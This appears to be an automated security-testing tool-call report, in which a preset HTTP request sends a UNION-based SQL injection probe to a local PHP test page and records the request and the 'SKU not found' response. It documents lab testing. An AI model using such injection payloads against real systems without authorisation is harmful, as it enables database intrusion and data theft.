# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_product_detail_sqli_u
- **Call ID**: 3EyhKF8eVGgoafaqK1bijz6vI8P

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1%27%20UNION%20SELECT%201%2C2%2C3%2C4%2C5--%20
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (259 bytes):
GET /sku_product_detail.php?id=1%2527%2520UNION%2520SELECT%25201%252C2%252C3%252C4%252C5--%2520 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 161ns, connect: 251.778µs, server: 23.720357ms, total: 25.147562ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:259] saved to /home/djx/yakit-projects/temp/http-request-2122676113.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-2793679447.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:44:11 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
